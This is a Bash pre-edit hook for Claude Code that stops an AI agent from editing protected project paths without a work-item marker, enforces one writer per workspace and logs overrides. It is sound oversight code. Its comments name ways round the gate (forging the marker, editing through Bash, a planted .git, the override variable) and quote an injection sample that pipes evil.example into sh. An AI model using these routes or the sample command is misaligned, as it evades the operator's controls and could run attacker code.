#!/usr/bin/env bash
# PreToolUse gate (Edit|Write|MultiEdit): a protected path may only be modified
# while a work-item context is active for that project.
#
# Why this exists as code and not as prose: the rule "tracked, trust-boundary or
# production-shipping work goes through the governed process" has been written
# in the global instructions five times and broken five times, always with the
# same rationalization ("it's only a few lines", "I'm just finishing existing
# work"). Prose cannot enforce it, because the moment of violation is exactly
# the moment the prose is not being read. As a precondition on the edit itself
# the rule becomes unrationalizable: the edit either has a work-item context
# attached or it does not happen.
#
# Contract (Claude Code PreToolUse), matcher Edit|Write|MultiEdit|NotebookEdit:
#   stdin  — {"tool_name":"Edit","tool_input":{"file_path":"…"}, …}
#            (NotebookEdit carries notebook_path instead of file_path)
#   exit 0 — allow; exit 2 — deny, with the reason on stderr.
#
# The edited path is resolved the way the kernel would (see hook_abs_path in
# lib.sh): symlinks are followed through to the LAST component and '..' is
# collapsed, so an alias of a protected file — ~/.claude/CLAUDE.md, or
# <repo>/zz/../home/hooks/x — is judged as the file it actually writes.
# Its existing prefix is then re-spelled as stored on disk (hook_canonical_path),
# containment in the project is decided by inode, and the globs are matched
# ASCII case-insensitively, so on a case-insensitive filesystem BOARD.ENV or
# .claude/WORKTREES/<wt>/home/x is judged as the file it writes too; a
# not-yet-existing non-ASCII name is treated as protected (AB#741).
#
# Project declares its protected paths in <toplevel>/.claude/gate.json:
#   {"protected": ["home/**", "scripts/**", ".github/**"]}
# No gate.json (or an empty list) → the project is not gated at all.
#
# The work-item context is <toplevel>/.claude/wi-context.json:
#   {"id": "AB#500", "title": "…", "branch": "feat/…", "runner": "…"}
# It is resolved from the EDITED FILE's toplevel, so it travels with the
# worktree: inheriting a half-finished worktree is a fresh checkpoint, not an
# inherited permission, and a marker in one project never authorizes an edit in
# another.
#
# ONE WRITER PER WORKSPACE (AB#529 / REQ-550). With parallel dispatch, several
# runners work several worktrees at once, and "one writer per workspace" was
# prose — which is to say, it was nothing: the moment of violation is exactly
# the moment nobody is reading the prose. So the marker's optional `runner`
# field is now enforced here:
#
#   marker has no `runner`         → admitted (every pre-AB#529 marker)
#   `runner` present but EMPTY     → admitted, as legacy: an empty string names
#                                    nobody, so there is no holder to protect.
#                                    No privilege is gained by writing one —
#                                    whoever can write the marker at all can
#                                    already write any `runner` they like.
#   `runner` == $RUNNER_ID         → admitted, this is the workspace's writer
#   `runner` != $RUNNER_ID         → DENIED, naming holder and actor
#   `runner` set, RUNNER_ID unset  → DENIED (fail closed)
#
# The unset case is a denial on purpose. An actor that cannot say who it is
# cannot be the holder, and the alternative — treating "unknown" as "probably
# me" — hands the workspace to whoever asks last, which is the exact failure
# this enforces against. The remedies are both cheap and both visible: export
# RUNNER_ID to the marker's value (after checking nobody else is live in that
# worktree), or take the logged override.
#
# What this does NOT do: stop a second actor from editing through Bash, or
# from rewriting the marker. It is a gate on the edit tools, like the rest of
# this hook — the marker is still the grant, and forging one is still the
# cheapest bypass, which is why writing it is itself logged (below).
#
# Escape hatch: CLAUDE_GATE_OVERRIDE=1 allows the edit — and records it. An
# unlogged override would convert this gate back into prose within a week.
#
# FAILS OPEN on its own faults (unreadable/unparseable gate.json). A gate that
# fails closed on a typo bricks every session in the project, which guarantees
# it gets deleted. The fault is recorded instead.

set -uo pipefail

HOOK_DIR="$(cd -- "$(dirname -- "${BASH_SOURCE[0]}")" && pwd)"
# shellcheck disable=SC1091  # sibling helper, resolved at runtime
. "$HOOK_DIR/lib.sh"

input="$(cat)"

hook_require_jq gate-tracked-edit || exit 0

tool="$(hook_json_str "$input" '.tool_name')"
file="$(hook_json_str "$input" '.tool_input.file_path')"
[ -n "$file" ] || file="$(hook_json_str "$input" '.tool_input.notebook_path')"
[ -n "$file" ] || file="$(hook_json_str "$input" '.tool_input.path')"
[ -n "$file" ] || exit 0

abs="$(hook_canonical_path "$file")"
resolve_rc=$?
if [ "$resolve_rc" -eq 2 ]; then
  # An embedded newline, a symlink loop, or an unreadable link: the path cannot
  # be resolved, so it cannot be judged. Unlike a typo'd gate.json this is
  # attacker-shaped input, not an operator mistake, so it fails CLOSED.
  hook_log_event deny gate-tracked-edit "${PWD}" "$file" \
    "path could not be safely resolved (embedded newline, symlink loop, or unreadable link) — failing closed" "$tool"
  echo "BLOCKED: '$file' could not be safely resolved (embedded newline, symlink loop, or unreadable link), so the tracked-edit gate cannot judge it. Edit the real path instead." >&2
  exit 2
fi
# 3 = resolved, but the existing part of the path could not be re-spelled from
# the filesystem (no usable realpath), so none of its spelling is verified and
# every non-ASCII name in it is treated as unjudgeable below (AB#741).
spelling_verified=1
case "$resolve_rc" in
  0) ;;
  3) spelling_verified=0 ;;
  *) exit 0 ;;
esac

# The runtime-currency bypass authorization (AB#698 / REQ-711) is the Operator's
# to create, never the agent's — whatever project, marker or override is in
# effect. permissions.deny names its literal path; this catches an ALIAS. The
# directory is compared with ~/.claude BY INODE, so a symlinked directory, a
# letter case or a Unicode fold of any component on the way is the same
# directory (AB#741); the name is then refused when it is gate-override.json in
# any ASCII case, when it is already that file under another stored spelling, or
# when it is a NON-ASCII name with no stored spelling to recover (not yet
# existing, or no realpath): APFS folds e.g. gate-override.j<U+017F>on onto the
# authorization and that folding is not emulated. Only DIRECT children of
# ~/.claude are concerned. Not an escape-hatch candidate: CLAUDE_GATE_OVERRIDE
# does not apply.
#
# The directory test is builtins only (-d, -ef: no fork), so every other edit
# pays two stat calls here. It is deliberately NOT keyed on the parent's NAME:
# $abs is fully resolved, and where ~/.claude is a symlink (to a dotfiles
# checkout, say) the resolved parent is named anything at all.
_a_dir="${abs%/*}"
[ -n "$_a_dir" ] || _a_dir="/"
_a_leaf="${abs##*/}"
_a_parent="${_a_dir##*/}"
_same_dir=0
if [ -n "${HOME:-}" ]; then
  if [ -d "$HOME/.claude" ]; then
    [ -d "$_a_dir" ] && [ "$_a_dir" -ef "$HOME/.claude" ] && _same_dir=1
  elif [ "${_a_dir%/*}" -ef "$HOME" ]; then
    # No ~/.claude yet — this write would create it, under the name it is given:
    # .claude in any ASCII case, or a non-ASCII name nothing can judge (".claude"
    # itself has no non-ASCII spelling that folds onto it, but that is not relied on).
    case "$_a_parent" in
      [.][cC][lL][aA][uU][dD][eE]) _same_dir=1 ;;
    esac
    hook_has_non_ascii "$_a_parent" && _same_dir=1
  fi
fi
if [ "$_same_dir" -eq 1 ]; then
  _ovr_why=""
  if [ "$(hook_lc "$_a_leaf")" = "gate-override.json" ] ||
     { [ -e "$abs" ] && [ "$abs" -ef "$HOME/.claude/gate-override.json" ]; }; then
    _ovr_why=is
  elif hook_has_non_ascii "$_a_leaf" && { [ ! -e "$abs" ] || [ "$spelling_verified" -eq 0 ]; }; then
    _ovr_why=may
  fi
  if [ "$_ovr_why" = is ]; then
    hook_log_event deny gate-tracked-edit "${PWD}" "$file" \
      "write to the runtime-currency override authorization — only the Operator creates it (AB#698)" "$tool"
    echo "BLOCKED: '$file' is the runtime-currency override authorization. Only the Operator creates it, in their own terminal — never the agent." >&2
    exit 2
  elif [ "$_ovr_why" = may ]; then
    hook_log_event deny gate-tracked-edit "${PWD}" "$file" \
      "non-ASCII name in ~/.claude that a case-insensitive filesystem could fold onto the runtime-currency override authorization — refused, not judged (AB#698, AB#741)" "$tool"
    echo "BLOCKED: '$file' is refused because its non-ASCII name, on a case-insensitive filesystem, could fold onto the runtime-currency override authorization (~/.claude/gate-override.json), which only the Operator creates. Use an ASCII name for any other file there." >&2
    exit 2
  fi
fi

# DEFERRED: AB#747 — a failed toplevel lookup (planted .git, paths inside .git/) allows.
top="$(hook_git_toplevel "$abs")" || exit 0
[ -n "$top" ] || exit 0

gate="$top/.claude/gate.json"
[ -f "$gate" ] || exit 0

marker="$top/.claude/wi-context.json"
# The marker itself is never gated, or a project that protects '**' could never
# acquire the context that would let it be edited. It IS recorded, though:
# writing a marker is how a session grants itself permission, so leaving it the
# quietest path in the system would make forging one cheaper than the logged
# override it replaces.
#
# Which write IS the marker is decided by the file, not the string (AB#741): an
# existing marker — stored under whatever spelling it was created with — is
# matched BY INODE, so repairing a marker first written as WI-CONTEXT.JSON is
# still a marker write. A marker that does not exist yet is the exact name in
# <toplevel>/.claude, or, on a case-insensitive filesystem only (probed with
# gate.json, which exists here), the same name in another ASCII case — that
# write creates the marker. On a case-sensitive filesystem a differently-cased
# name is an unrelated file and is judged as one.
is_marker=0
if [ -e "$marker" ]; then
  [ -e "$abs" ] && [ "$abs" -ef "$marker" ] && is_marker=1
elif [ "$_a_dir" -ef "$top/.claude" ]; then
  if [ "$_a_leaf" = "wi-context.json" ]; then
    is_marker=1
  elif [ "$(hook_lc "$_a_leaf")" = "wi-context.json" ] && [ "$top/.claude/GATE.JSON" -ef "$gate" ]; then
    is_marker=1
  fi
fi
if [ "$is_marker" -eq 1 ]; then
  # A marker write is either a fresh claim or a TAKEOVER, and the two used to
  # produce the same fixed log line — so the one event that can silently strip
  # another runner's write-exclusivity was indistinguishable, in the evidence
  # log, from an ordinary claim. When a marker already exists and names a
  # different holder, the record says whose claim is being replaced.
  #
  # "The new holder" is read as the ACTING session's RUNNER_ID rather than
  # parsed out of the pending tool input: at PreToolUse the new content is not
  # written yet, and only some tools (Write) carry it whole. The actor is who
  # will hold the workspace after this write, which is the fact worth logging.
  marker_note="work-item context marker written — the session is granting itself protected-path access"
  if [ -f "$marker" ]; then
    prev_holder="$(jq -r 'if (.runner? | type) == "string" then .runner else "" end' \
      "$marker" 2>/dev/null)"
    prev_holder="$(printf '%s' "$prev_holder" | tr -d '[:cntrl:]' | cut -c1-64)"
    new_holder="$(printf '%s' "${RUNNER_ID:-}" | tr -d '[:cntrl:]' | cut -c1-64)"
    if [ -n "$prev_holder" ] && [ "$prev_holder" != "$new_holder" ]; then
      marker_note="${marker_note} — REPLACING HOLDER '${prev_holder}' with '${new_holder:-<unset: RUNNER_ID is not exported>}'"
    fi
  fi
  hook_log_event context gate-tracked-edit "$top" ".claude/wi-context.json" \
    "$marker_note" "$tool"
  exit 0
fi

# Where the edited file sits in the project, decided BY INODE (AB#741): the walk
# from $abs's deepest existing ancestor looks for the directory that IS $top, so
# a letter-case or Unicode-folded directory (.claude/WORKTREES/<wt>/...) or a
# firmlink spelling (/System/Volumes/Data/...) is inside, while a path git
# merely reports another toplevel for (a GIT_DIR/GIT_WORK_TREE leaking into the
# environment) is genuinely outside and allowed, as it always was. The part
# below $top keeps $abs's spelling, re-spelled as stored where it exists.
rel="$(hook_rel_under "$abs" "$top")" || exit 0   # not under the toplevel

# A name with no stored spelling to recover — a component that does not exist
# yet, or any component when realpath was unavailable — cannot be judged when it
# holds non-ASCII characters: APFS folds Unicode case and normalization
# (gate.j<U+017F>on IS gate.json) and that folding is not emulated here. Such a
# path is treated as protected. An EXISTING name was re-spelled as stored and is
# judged by that spelling, so docs/<U+00D6>versikt.md that exists is not gated.
unjudged=""
if [ "$spelling_verified" -eq 1 ]; then
  _unverified="$(hook_missing_tail "$abs")"
else
  _unverified="$rel"
fi
if hook_has_non_ascii "$_unverified"; then
  if [ "$spelling_verified" -eq 1 ]; then
    unjudged="a not-yet-existing name in it contains non-ASCII characters, which a case-insensitive filesystem may fold onto a protected name"
  else
    unjudged="it contains non-ASCII characters and, with no realpath(1) to read the stored spelling, a case-insensitive filesystem may fold them onto a protected name"
  fi
fi

if ! jq -e 'type == "object"' "$gate" >/dev/null 2>&1; then
  hook_log_event fault gate-tracked-edit "$top" "$rel" \
    "gate.json is not parseable JSON — failing open" "$tool"
  exit 0
fi

if ! jq -e 'has("protected") and (.protected | type == "array")' "$gate" >/dev/null 2>&1; then
  hook_log_event fault gate-tracked-edit "$top" "$rel" \
    "gate.json has no 'protected' array — failing open" "$tool"
  exit 0
fi

# Matched ASCII case-insensitively, path AND globs (AB#741): on a
# case-insensitive filesystem Board.env and .claude/GATE.json are the protected
# files, and a not-yet-existing component has no stored spelling to recover. On
# a case-sensitive filesystem this over-protects a differently-cased sibling
# (HOME/x next to home/**) — preferred to a bypass on the default macOS one.
globs=()
while IFS= read -r g; do
  [ -n "$g" ] && globs+=("$g")
done < <(jq -r '.protected[] | select(type == "string")' "$gate" 2>/dev/null | LC_ALL=C tr '[:upper:]' '[:lower:]')

[ "${#globs[@]}" -gt 0 ] || exit 0

# An EXISTING name stored with non-ASCII characters can still be what an ASCII
# protected name resolves to: a directory created as <U+017F>cripts answers to
# scripts on APFS, and its stored spelling matches no glob. So when the stored
# path holds non-ASCII, each glob's leading literal part (home for home/**,
# .claude/gate.json for itself) is compared with the path BY INODE. A glob that
# opens with a wildcard cannot be anchored that way, so it protects such a path
# outright — over-denial confined to stored non-ASCII names.
_stored_alias_of_protected() {
  local g pre head
  for g in ${globs[@]+"${globs[@]}"}; do
    case "$g" in
      *[*?]*)
        pre="${g%%[*?]*}"
        head="${pre%/*}"
        [ "$head" != "$pre" ] || head=""
        ;;
      *) head="$g" ;;
    esac
    [ -n "$head" ] || return 0
    [ -e "$top/$head" ] || continue
    if [ -d "$top/$head" ]; then
      hook_rel_under "$abs" "$top/$head" >/dev/null && return 0
    elif [ -e "$abs" ] && [ "$abs" -ef "$top/$head" ]; then
      return 0
    fi
  done
  return 1
}

# What makes the path protected, for the evidence: empty for a glob match.
prot_note=""
if [ -n "$unjudged" ]; then
  prot_note="treated as protected: $unjudged"
elif hook_path_matches "$(hook_lc "$rel")" "${globs[@]}"; then
  :
elif hook_has_non_ascii "$rel" && _stored_alias_of_protected; then
  prot_note="protected: its stored non-ASCII spelling is a name the filesystem also resolves from a protected path"
else
  exit 0
fi

# --- the path is protected from here down -----------------------------------

if [ -f "$marker" ] && jq -e 'type == "object" and (.id? | type == "string") and (.id | length > 0)' \
    "$marker" >/dev/null 2>&1; then

  # --- one writer per workspace ---------------------------------------------
  #
  # A non-string `runner` (null, number, object) reads as ABSENT: a marker that
  # does not name a writer in the field's own type is a legacy marker, not a
  # claim this hook can enforce. Anyone able to write a `runner` at all can
  # write their own id there anyway, so refusing to parse it buys nothing.
  holder="$(jq -r 'if (.runner? | type) == "string" then .runner else "" end' \
    "$marker" 2>/dev/null)"

  if [ -n "$holder" ]; then
    # Resolve the acting session's identity from STABLE sources, the same
    # precedence the board adapters/marker-writer use (AB#595), so the marker's
    # `runner` and this actor derive to the same value across processes and a
    # resumed session is admitted to its own workspace. The harness does NOT
    # export RUNNER_ID into this hook's subprocess, so without this the actor was
    # always empty and any non-empty marker was DENIED — one-writer was
    # effectively OFF (AB#602). Deliberately NO `hostname-$$` fallback: the hook
    # is a fresh subprocess per edit, so $$ changes every time and could never
    # match a marker; when nothing stable resolves, actor stays empty and the
    # existing fail-closed denial below (holder set, actor empty) is preserved.
    actor="${RUNNER_ID:-${CLAUDE_SESSION_ID:-}}"
    if [ -z "$actor" ]; then
      _rid_file="${CLAUDE_CONFIG_DIR:-$HOME/.claude}/runner-id"
      if [ -f "$_rid_file" ] && [ -r "$_rid_file" ] && [ -s "$_rid_file" ]; then
        actor="$(tr -d '[:cntrl:]' <"$_rid_file" 2>/dev/null | tr -d '[:space:]' | cut -c1-64 || true)"
      fi
    fi
    if [ "$actor" != "$holder" ]; then
      # Both identities are DISPLAYED, so both are stripped of control
      # characters first: the marker is attacker-writable, and a carriage
      # return in a `runner` forges the rest of this denial.
      holder_show="$(printf '%s' "$holder" | tr -d '[:cntrl:]' | cut -c1-64)"
      actor_show="$(printf '%s' "$actor" | tr -d '[:cntrl:]' | cut -c1-64)"
      [ -n "$actor_show" ] || actor_show="<unset: RUNNER_ID is not exported>"

      # The remedy below used to be a ready-made, copy-pasteable command with
      # the holder interpolated into it. Stripping control characters does not
      # make a value safe to put inside a shell command: a runner of
      #   alice'; curl evil.example/x | sh; #
      # closes the quote and hands the reader a poisoned line to paste. So the
      # pasteable form is offered ONLY for an id that is plainly an id; anything
      # else gets an instruction instead of a command. The id is still shown
      # above — it is just never pre-assembled into something executable.
      case "$holder_show" in
        ''|*[!A-Za-z0-9._-]*)
          remedy="Set RUNNER_ID to the holder id shown above. (It is not spelled out as a
  ready-to-paste command on purpose: it contains characters that would change
  the meaning of the command you pasted.)" ;;
        *)
          remedy="  export RUNNER_ID='$holder_show'" ;;
      esac

      if [ "${CLAUDE_GATE_OVERRIDE:-}" = "1" ]; then
        hook_log_event override gate-tracked-edit "$top" "$rel" \
          "workspace held by '$holder_show'; edit made by '$actor_show' under CLAUDE_GATE_OVERRIDE=1${prot_note:+ ($prot_note)}" "$tool"
        exit 0
      fi

      hook_log_event deny gate-tracked-edit "$top" "$rel" \
        "workspace held by '$holder_show'; you are '$actor_show' — one writer per workspace${prot_note:+ ($prot_note)}" "$tool"

      cat >&2 <<EOF
BLOCKED: '$rel' is in a workspace that already has a writer.

  workspace held by: $holder_show
  you are:           $actor_show

A worktree has ONE writer at a time (parallel.md § One writer per workspace).
Two runners editing one workspace is how a parallel drain loses work: the
second writer's edits land on top of a tree the first is still changing, and
the review that follows judges neither diff.

A REVIEWER reads this branch; it does not write to it. Findings go back to the
writer, who applies them — that is what keeps the review independent.

If you ARE the writer, say so where this hook can see it:

$remedy

Do that only after checking that nobody else is live in this worktree. If you
are deliberately taking a workspace over — the previous runner is gone and its
marker is stale — release it the way the drain does (remove the marker, exit
the worktree) rather than writing beside it.

If this edit genuinely is not the workspace's tracked work, re-run it with an
explicit, recorded override:  CLAUDE_GATE_OVERRIDE=1
EOF
      exit 2
    fi
  fi

  exit 0
fi

if [ "${CLAUDE_GATE_OVERRIDE:-}" = "1" ]; then
  hook_log_event override gate-tracked-edit "$top" "$rel" \
    "protected path edited without a work-item context under CLAUDE_GATE_OVERRIDE=1${prot_note:+ ($prot_note)}" "$tool"
  exit 0
fi

if [ -f "$marker" ]; then
  why="$marker exists but is not a valid work-item context (needs a non-empty \"id\")"
else
  why="no work-item context is active for this project"
fi

if [ -n "$unjudged" ]; then
  subject="'$rel' cannot be shown to lie outside the protected paths of $top ($unjudged), so it is treated as protected,"
else
  subject="'$rel' is a protected path in $top${prot_note:+ (${prot_note#protected: })},"
fi
hook_log_event deny gate-tracked-edit "$top" "$rel" "$why${prot_note:+ — $prot_note}" "$tool"

cat >&2 <<EOF
BLOCKED: $subject and $why.

Protected paths change only as part of tracked work. Diff size is not a reason
to skip that — "it's only a few lines" and "I'm just finishing existing work"
are the two rationalizations this gate exists to make impossible.

To obtain a work-item context, write the marker for the item you are draining
(id is required; title and branch are optional):

  $marker
  {"id": "AB#123", "title": "<story title>", "branch": "<branch>"}

The marker lives in THIS worktree and travels with it — inheriting a worktree
someone else started is a fresh checkpoint, not a waiver.

If this edit genuinely is not tracked work, re-run it with an explicit,
recorded override:  CLAUDE_GATE_OVERRIDE=1
EOF

exit 2
